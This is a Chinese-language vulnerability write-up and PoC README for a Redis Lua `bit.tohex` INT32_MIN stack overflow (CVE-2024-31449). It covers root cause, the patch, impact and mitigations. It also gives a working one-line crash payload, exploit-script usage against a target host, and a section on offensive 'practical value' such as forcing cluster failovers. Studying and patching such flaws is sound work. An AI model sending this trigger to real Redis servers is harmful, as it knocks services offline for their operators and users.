# CVE-2024-31449 — Redis Lua `bit.tohex` 栈缓冲区溢出

> 仅供授权安全研究与防御学习。本漏洞为**认证后 DoS**（理论上存在 RCE 可能但极难）。

## 一、漏洞信息

| 项 | 值 |
|---|---|
| **CVE** | CVE-2024-31449 |
| **CVSS 3.1** | 7.0 High (`AV:L/AC:H/PR:L/UI:N/S:U/C:H/I:H/A:H`) |
| **类型** | CWE-787 越界写 / 栈缓冲区溢出 |
| **影响版本** | Redis 2.6 ~ 6.2.15、7.0.0 ~ 7.2.5、7.3.0 ~ 7.4.0 |
| **修复版本** | 6.2.16、7.2.6、7.4.1 |
| **认证要求** | 认证后（需可执行 `EVAL`，即 `+@scripting` 或 `+@all`） |
| **披露** | 2024-10，发现者 Shenzhen Ankki Technologies (ankki-zsyang) |
| **GHSA** | GHSA-whxg-wx83-85p5 |

## 二、漏洞成因（根因）

漏洞位于 `deps/lua/src/lua_bit.c` 的 `bit_tohex()` 函数：

```c
static int bit_tohex(lua_State *L) {
    UBits b = barg(L, 1);
    SBits n = lua_isnone(L, 2) ? 8 : (SBits)barg(L, 2);
    const char *hexdigits = "0123456789abcdef";
    char buf[8];                              // ← 仅 8 字节栈缓冲区
    int i;
    if (n < 0) { n = -n; hexdigits = "0123456789ABCDEF"; }  // ← BUG 在此
    if (n > 8) n = 8;                         // ← 截断失效
    for (i = (int)n; --i >= 0; )              // ← 循环次数爆炸
        { buf[i] = hexdigits[b & 15]; b >>= 4; }
    lua_pushlstring(L, buf, (size_t)n);
    return 1;
}
```

**关键缺陷：INT32_MIN 取反溢出**

当第二个参数 `n = -2147483648`（即 `INT32_MIN = 0x80000000`）时：

1. `n < 0` 成立，执行 `n = -n`；但在二进制补码中，**INT32_MIN 取反仍是 INT32_MIN**（有符号整数溢出），`n` 仍为负数 `-2147483648`
2. `n > 8` 判断：`-2147483648 > 8` 为 **false**（有符号比较），上限截断 `n = 8` 未生效
3. 循环以 `i = (int)n = -2147483648` 开始，`--i >= 0` 将迭代数十亿次，`buf[i]` 大幅越界写 → **栈缓冲区溢出**
4. `lua_pushlstring(L, buf, (size_t)n)` 中 `n` 转为 `size_t` 后变成约 18 EB 的巨大无符号数

INT32_MIN 是唯一一个无法被正确取反的 32 位有符号整数，这正是漏洞触发的充要条件。

### 补丁（一行）

```c
if (n == INT32_MIN) n = INT32_MIN+1;   // ← 新增：显式处理边界值
if (n < 0) { n = -n; hexdigits = "0123456789ABCDEF"; }
```

将 INT32_MIN 改为 `INT32_MIN+1`（-2147483647），该值可被安全取反为 2147483647，再被 `if (n > 8) n = 8` 截断。

- 修复 commit (main): `3a2669e8aea6723a7a3fb9daf0ea888435df9191`
- 7.2 分支: `fe8de4313f85e0f8af2eff1f78b52cfe56fb4c71`

## 三、漏洞危害

| 维度 | 评估 |
|---|---|
| **可用性** | **致命** — 单条 `EVAL` 命令即可让 Redis 进程 SIGSEGV 崩溃，服务中断 |
| **完整性/机密性** | CVSS 标注 C:H/I:H，但实际 RCE **极难**（见下） |
| **触发条件** | 仅需认证后执行一条 Lua 脚本，攻击复杂度低 |
| **稳定性** | 100% 崩溃，无不确定性 |

### RCE 难度分析

溢出写入字节受限于十六进制字符（`0x30-0x39`、`0x41-0x46`），且现代 Redis 二进制启用了完整保护：

| 保护 | 状态 | 影响 |
|---|---|---|
| Stack Canary | 启用 | canary 被覆盖，但 hex 字符难以匹配预期值 → `__stack_chk_fail` |
| ASLR | 启用 | 返回地址随机化 |
| NX (DEP) | 启用 | 栈不可执行 |
| PIE | 启用 | 基址随机化 |
| Full RELRO | 启用 | GOT 只读 |

受限字符集 + 完整保护 = 实战中难以构造可控的 RIP 劫持。**当前公开评估：DoS 可行，RCE 需配合独立信息泄露漏洞才有理论可能**。

## 四、如何利用

### PoC（一行触发）

```redis
EVAL "return bit.tohex(65535, -2147483648)" 0
```

### 本项目利用脚本

```bash
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379          # 触发崩溃
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379 --no-crash  # 仅探测（可能崩溃）
python3 src/exploit.py --rhost 127.0.0.1 --rport 6379 --auth <密码>
```

### 触发参数

- 第一个参数（值）：任意数字，如 `65535`
- 第二个参数（长度）：**必须恰好是 `-2147483648`**（INT32_MIN），其他负值会被正确取反并截断至 8

## 五、实测结果（本环境）

| 场景 | 结果 |
|---|---|
| Redis 7.2.4 触发 `bit.tohex(65535, -2147483648)` | 进程 SIGSEGV，容器退出码 139，日志含 `Crashed running the instruction at:` + BUG REPORT |
| Redis 7.2.6（修复版）触发 | 返回 `00000000`，进程正常 |
| 攻击后自动重连检测 | 确认服务不可达 → DoS 成功 |

崩溃日志特征：

```
1:M ... # Crashed running the instruction at: 0x...
1:M ... # Bio worker thread #0/1/2 terminated
=== REDIS BUG REPORT START ===
```

## 六、后利用 / 实战价值

- **直接价值**：对认证用户实现无条件 DoS，Redis 不可用即拖垮依赖它的业务（缓存击穿、会话失效等）
- **间接价值**：在多实例/集群中，可针对单节点制造故障，触发主从切换/重新选主，配合其他漏洞放大攻击面
- **RCE 探索方向**（理论）：① 结合独立信息泄露破 ASLR；② 利用溢出破坏 Lua VM 栈内结构而非返回地址；③ 针对紧邻缓冲区的特定 Redis 数据结构

## 七、修复与缓解

1. **升级**：升级至 6.2.16 / 7.2.6 / 7.4.1 及以上
2. **ACL 收敛**：使用 ACL 限制普通账号的 `+@scripting`（EVAL/EVALSHA）权限
3. **认证**：必须设置强密码，禁止未授权访问（本漏洞需认证后触发）
4. **监控**：审计异常的 `EVAL` 调用，特别是包含 `bit.tohex` 且参数为极大负数的脚本

## 八、复现环境

- **Docker 镜像**：`redis:7.2.4-bookworm`（漏洞版）/ `redis:7.2.6`（修复对比）
- **本仓库分支**：`cve-2024-31449`
- **一键启动**：`bash scripts/start.sh && python3 src/exploit.py`

## 九、参考资料

- NVD: https://nvd.nist.gov/vuln/detail/CVE-2024-31449
- GHSA-whxg-wx83-85p5: https://github.com/redis/redis/security/advisories/GHSA-whxg-wx83-85p5
- 修复 commit: https://github.com/redis/redis/commit/3a2669e8aea6723a7a3fb9daf0ea888435df9191
- PoC 仓库: https://github.com/daeseong1209/CVE-2024-31449
